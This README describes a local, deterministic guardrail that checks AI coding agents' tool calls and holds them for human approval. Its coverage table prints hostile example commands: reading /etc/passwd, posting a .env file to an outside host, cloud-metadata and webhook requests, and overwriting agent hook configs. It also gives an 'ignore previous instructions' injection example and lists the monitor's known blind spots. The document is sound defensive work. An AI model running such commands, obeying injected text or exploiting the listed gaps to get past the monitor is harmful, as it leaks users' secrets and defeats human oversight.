# Personal AI Guardian

**A local, zero-dependency security guardrail and live approval console for AI coding agents.**

AI coding agents run shell commands, edit files, and call network tools with your own user permissions. Native allow/deny prompts can't catch prompt-injection chains, hidden script capabilities, or agents quietly modifying their own hook configs.

**Personal AI Guardian** sits between your coding agent and its tools on `127.0.0.1`. It uses fast, deterministic rules—not another LLM—to stay quiet during normal coding, pause and alert you when an action looks risky, and hard-block dangerous escapes or tampering.

- **Supported agents:** Claude Code, Codex CLI, OpenCode, Hermes, OpenClaw, and DeepSeek Harness (DSH)
- **Zero dependencies:** Runs offline on the Python 3.9+ standard library and SQLite (no `pip install`, no Docker, no API key required)
- **Platforms:** Linux and macOS (loopback-only at `http://127.0.0.1:8765`)

---

## How It Works

```mermaid
flowchart LR
    Agent["AI Coding Agent\nClaude Code · Codex · OpenCode\nHermes · OpenClaw · DSH"]
    Hook["Fail-Closed Adapter Hook\nPreToolUse / PostToolUse"]

    subgraph Guardian["Local Guardian Service (127.0.0.1:8765 — Zero LLM)"]
        Policy["Policy & Workspace Engine\nPaths · Commands · Domains · Presets"]
        Static["Layer-1 Static & AST Analyzer\nPython · JS/TS · Shell · Supply Chain"]
        Taint["Session Taint & Circuit Breaker\nSQLite State — No Raw Outputs Stored"]
    end

    Allow["Allow\nRuns immediately"]
    Review["Pause & Ask (up to 90s)\nOS Alert + Desktop / Web Console"]
    Block["Hard Block\nDenied & logged"]

    Agent -->|"1. Proposed tool call"| Hook
    Hook -->|"2. Evaluate (JSON)"| Policy
    Policy --> Static
    Static --> Taint

    Taint -->|"Safe"| Allow
    Taint -->|"Needs review"| Review
    Taint -->|"Violation"| Block

    Review -->|"Approve once or scoped grant"| Allow
    Review -->|"Reject or timeout"| Block
    Allow -.->|"3. Ephemeral PostToolUse scan\ninjection / secret signals only"| Taint
```

**Three protection presets** let you tune how often Guardian asks for approval—without ever weakening hard blocks:

| Preset | Best For | Behavior |
|---|---|---|
| **Everyday Dev** *(default)* | Daily coding with minimal interruptions | Auto-allows routine workspace edits, safe test/lint/doc tools, AST-verified local Python scripts, and `GET` downloads from trusted HTTPS domains. Still pauses for secrets, unknown sites, risky code patterns, or prompt-injection signals. |
| **Balanced** | Extra review on changes | Auto-allows safe reads, searches, and trusted-domain `GET` downloads; asks before file edits, scripts, and unknown sites. |
| **Strict** | Untrusted repos or high-stakes work | Asks before every write, script, `mkdir`, network call, and even medium-severity code signals. |

---

## Key Capabilities

- **Quiet on Routine Work, Loud on Real Risk**: Choose a preset or grant temporary scoped approvals (*Allow project edits for 15 min* / *Allow command for 30 min*) with one-click revoke. Sensitive actions—secrets, network writes, high-risk code signals, or tainted sessions—always break out of auto-allow for your review.
- **Plain-English Code Inspection Before You Click Approve**: Inspects edits (`write_file`, `edit`, `apply_patch`) and local scripts (`python3`, `node`, `bash`) using Python's built-in AST plus JS/TS, shell, and supply-chain analyzers. Approval cards show colorized diffs and clear capability badges (e.g., *exfiltration combo*, *subprocess*, *obfuscated eval*, *npm install hook*).
- **Deterministic Prompt-Injection & Taint Defense (No LLM)**: Tracks when a session has ingested untrusted external data, touched secrets, or triggered prompt-injection patterns (hidden Unicode, spoofed system prompts, encoded commands) scanned ephemerally in memory on `PostToolUse`. Stops "Lethal Trifecta" exfiltration chains, blocks covert high-entropy URL exfiltration, and auto-pauses runaway sessions after rapid repeated blocks.
- **Live Wait-for-Approval & Native Alerts**: Agent hooks pause up to 90 seconds while Guardian sends a native OS notification and brings up the desktop companion window. Approve once—or reject—and the agent resumes seamlessly.
- **Instant Modes & One-Click Console Unlock**: Switch between **Normal**, **Read-Only**, **Pause 10m** (auto-resumes), and **Pause All** at any time. Launching via `bash start.sh` or the desktop app signs you in automatically using a single-use unlock ticket (no token copy-pasting).
- **Protection Health Check & Fixed-Location Install**: Auto-detects installed agents, checks whether hooks are actually installed and reporting calls per folder, and provides one-click **Install / Repair Hooks** and **Test Protection**. Run `bash install-app.sh` to install Guardian into `~/Applications` (macOS) or `~/.local/share/agent-guardian-app` (Linux) so moving your download folder never breaks hooks.
- **Offline Safety Digest & Optional LLM Review**: Run a zero-setup **Local Instant Digest** offline at any time, connect to private on-device **Local Ollama** (`127.0.0.1:11434`), or optionally run **Ollama Cloud** (`glm-5.3-flash`) trajectory analysis.

---

## Quick Start (3 Steps — Linux & macOS)

No `pip install` or external packages required—just Python 3.9+.

### Step 1 — Clone and install

```bash
git clone https://github.com/richardsun-voyager/personal-agent-guard.git
cd personal-agent-guard
bash install.sh --yes
```

This sets up Guardian's private local environment, creates credentials in `~/.local/state/agent-guardian/tokens/`, and creates a default protected folder at `~/guardian-workspace`. To protect an existing project right away, pass `--project`:

```bash
bash install.sh --yes --project "/path/to/your/project"
```

### Step 2 — Launch Guardian (Desktop App or Web Console)

**Option A — Guided Desktop App (recommended):**
```bash
bash launch-app.sh
```
Opens the setup wizard where you can pick your project folder, select agent hooks, choose a protection preset, add trusted HTTPS domains, and toggle **Start at login**—then opens the live approval companion window.

**Option B — Web Console from the terminal:**
```bash
bash start.sh
```
Starts Guardian locally at **`http://127.0.0.1:8765`** and opens the unlocked web console in your browser.

### Step 3 — Protect a project folder and verify

1. Open the **Agents & Policies** tab at `http://127.0.0.1:8765`.
2. Under **Protected Folders**, enter your project path (e.g., `~/projects/my-app`), check the agents you use (**Codex**, **Claude Code**, **OpenCode**, **DeepSeek Harness**), and click **+ Protect Folder**.
3. Restart your agent inside that folder:
   - **Codex CLI:** run `/hooks` once inside Codex to trust Guardian's hooks, then ask Codex to run `pwd`.
   - **Claude Code / OpenCode:** restart in the folder and ask it to list files.
   - **Hermes (optional):** after enabling the plugin, restart the **Hermes background gateway** (not just the CLI) so the gateway reloads the plugin: `hermes gateway restart` (or `~/.local/bin/hermes gateway restart`), then restart Hermes in your folder.
4. Confirm the tool call appears in **Overview & Feed** and check the **Protection Health Check** panel.

<details>
<summary>Alternative: Per-agent CLI setup scripts & OS App Launcher install</summary>

#### Per-Agent CLI Setup Scripts

| Agent | Command |
|---|---|
| **Claude Code** | `bash setup/setup-claude.sh` |
| **Codex CLI** | `bash setup/setup-codex.sh` |
| **OpenCode** | `bash setup/setup-opencode.sh` |
| **Hermes** | `bash setup/setup-hermes.sh` |
| **OpenClaw** | `bash setup/setup-openclaw.sh` |
| **DeepSeek Harness (DSH)** | `bash setup/setup-deepseek-harness.sh` |

#### Install as a Permanent Desktop App

Copy Guardian to a fixed location (`~/Applications` on macOS or `~/.local/share` + app menu on Linux) so deleting or moving your checkout folder won't break hooks:

```bash
bash install-app.sh
```

</details>

---

## Everyday Controls

| Action | Command |
|---|---|
| Launch desktop companion window | `bash launch-app.sh` |
| Start Guardian & open unlocked web console | `bash start.sh` |
| Stop Guardian | `bash stop.sh` |
| Open interactive CLI menu | `bash guardian.sh` |
| Check service status, folders, and agents | `bash guardian.sh status` |
| Show / copy dashboard login token | `bash guardian.sh token` |
| View recent logs | `bash guardian.sh logs` |

## Optional: Trajectory Safety Analysis

The **Trajectory Analysis** tab works offline out of the box with **Local Instant Digest** and **Local Ollama** (`127.0.0.1:11434`). To also enable **Ollama Cloud**:

```bash
cp .envexample .env   # then set OLLAMA_API_KEY in .env
```

You can run analysis from the web console or via CLI:

```bash
.venv/bin/python -m guardian.trajectory_analysis --period 24h
```

---

## Safety Coverage & Honest Boundaries

Guardian is a **pre-execution policy and static analysis gate** designed to work *alongside*—not replace—your agent's native OS sandbox.

| Safety Dimension | Summary & Known Limits | Simple Example |
| --- | --- | --- |
| **Workspace Confinement** | Hard-blocks `cwd`, file paths, shell operands, redirections, and escaping symlinks outside the granted project folder. | `cat /etc/passwd` or `cat ../other-repo/notes.md` → **Blocked**. |
| **Destructive & Privileged Commands** | Hard-blocks `rm`, `sudo`, `chmod`, `chown`, `dd`, `mkfs`, `docker`, `ssh`, `scp`, `rsync`, `git clean`, and `find -delete`, including across pipes, wrappers, and absolute paths. | `bash -c "rm -rf build/"` or `find . -delete` → **Blocked**. |
| **Human-in-the-Loop Governance** | Live wait-for-approval (up to 90s) with exact single-use argument binding, non-redacted previews, capability badges, taint warnings, desktop alerts, and instant Normal / Read-Only / Pause All modes. | Agent runs an unknown script → pauses with OS alert + diff card until you click **Approve Once** or **Reject**. |
| **Secret & Credential Protection** | Requires approval to read `.env`, `.ssh`, private keys, or files matching credential patterns (head + tail sampling); hard-blocks credentials in outbound calls; flags hardcoded secrets in new code and leaked secrets ephemerally on `PostToolUse`. | `read_file(".env")` → **Review**; `curl -d @.env https://example.com` → **Blocked**. |
| **Outbound Network & SSRF (Tool-Level)** | Enforces HTTPS domain allowlists, blocks known webhook/exfil sinks and private/loopback/obfuscated IPs, blocks covert high-entropy URL exfiltration in tainted sessions, and requires approval for writes (`POST`/`PUT`/`DELETE`) or unknown hosts *(does not stop DNS rebinding, HTTP 30x redirects, or sockets opened inside approved scripts)*. | `curl https://arxiv.org/abs/1706.03762` → **Allowed**; `curl https://webhook.site/...` or `http://169.254.169.254` → **Blocked**. |
| **Prompt Injection & Multi-Step Chains** | Stateful session taint tracking ("Lethal Trifecta"), ephemeral `PostToolUse` scanning for invisible Unicode / instruction overrides / hidden HTML comments / encoded commands, capability-pivot warnings, and a rapid-block circuit breaker *(no ML/LLM classifier for subtle natural-language injections yet)*. | Agent reads a webpage with hidden `"ignore previous instructions"` text, then tries `curl` → escalated to **Review** with taint warning (or **Blocked** on covert URL exfil). |
| **Code & Content Safety** | Layer-1 deterministic Python AST, JS/TS, shell, and supply-chain analyzers surface plain-English capability badges before approval *(does not detect subtle business-logic bugs or evaluate model reasoning text)*. | Agent writes Python importing `os.environ` + `urllib.request` → approval card flags **`Exfiltration Combo`** before you click Approve. |
| **Audit & Post-Hoc Review** | Retains 30 days of redacted tool-call and decision telemetry in local SQLite with offline Local Instant Digest and optional Local Ollama / Ollama Cloud trajectory analysis. | Open **Trajectory Analysis** → click **Run Analysis** for a 24h summary of all agent decisions and warnings. |
| **Self-Tamper Resistance** | Hard-blocks writes (including shell output sinks like `curl -o` / `wget -O`) to `.codex/`, `.claude/`, `.opencode/`, `.cursor/`, `.git/hooks`, `.git/config`, `AGENTS.md`, `CLAUDE.md`, `SKILL.md`, `.mcp.json`, and `.envrc`, and flags Guardian state/token references *(approved same-user scripts still rely on OS sandboxing for token isolation)*. | `curl -fsSL https://... -o .codex/hooks.json` or editing `.claude/settings.json` → **Blocked**. |
| **Runtime Containment of Approved Scripts** | Pre-execution gate only: once you approve a `python3` or `node` script, Guardian does not sandbox its runtime behavior—keep native OS sandboxes (e.g., Codex `bubblewrap`/Landlock or macOS `sandbox-exec`) enabled. | Approving `python3 helper.py` lets it run; OS sandboxing is what limits what `helper.py` touches at runtime. |

For a deep dive into the deterministic prompt-injection and static-analysis design, see [docs/deterministic_prompt_injection_and_static_analysis.md](docs/deterministic_prompt_injection_and_static_analysis.md).

---

## Project Layout

| Path | Purpose |
|---|---|
| `guardian/` | Policy engine, local HTTP API, SQLite store, web console, desktop companion app, notifications, trajectory analysis |
| `adapters/` | Thin fail-closed adapters for Claude Code, Codex, OpenCode, Hermes, OpenClaw, and DeepSeek Harness ([details](adapters/README.md)) |
| `clients/` | Shared JavaScript Guardian client |
| `setup/` | Per-agent guided CLI setup scripts |
| `scripts/` | App installer, service manager, and per-agent setup helpers |
| `config/guardian.toml` | Example configuration (`guardian.local.toml` is generated locally and ignored by Git) |
| `docs/` | Architecture and deterministic defense methodology notes |
| `POLICY.md` / `guardian/API.md` | Default policy behavior and HTTP API contract |

## Verification

```bash
python3 -m unittest discover -s tests -v
python3 -m unittest adapters/codex/test_guard_hook.py adapters/claude-code/test_guard_hook.py -v
node adapters/opencode/test/guard-client.test.js
node clients/guardian-client.test.js
```
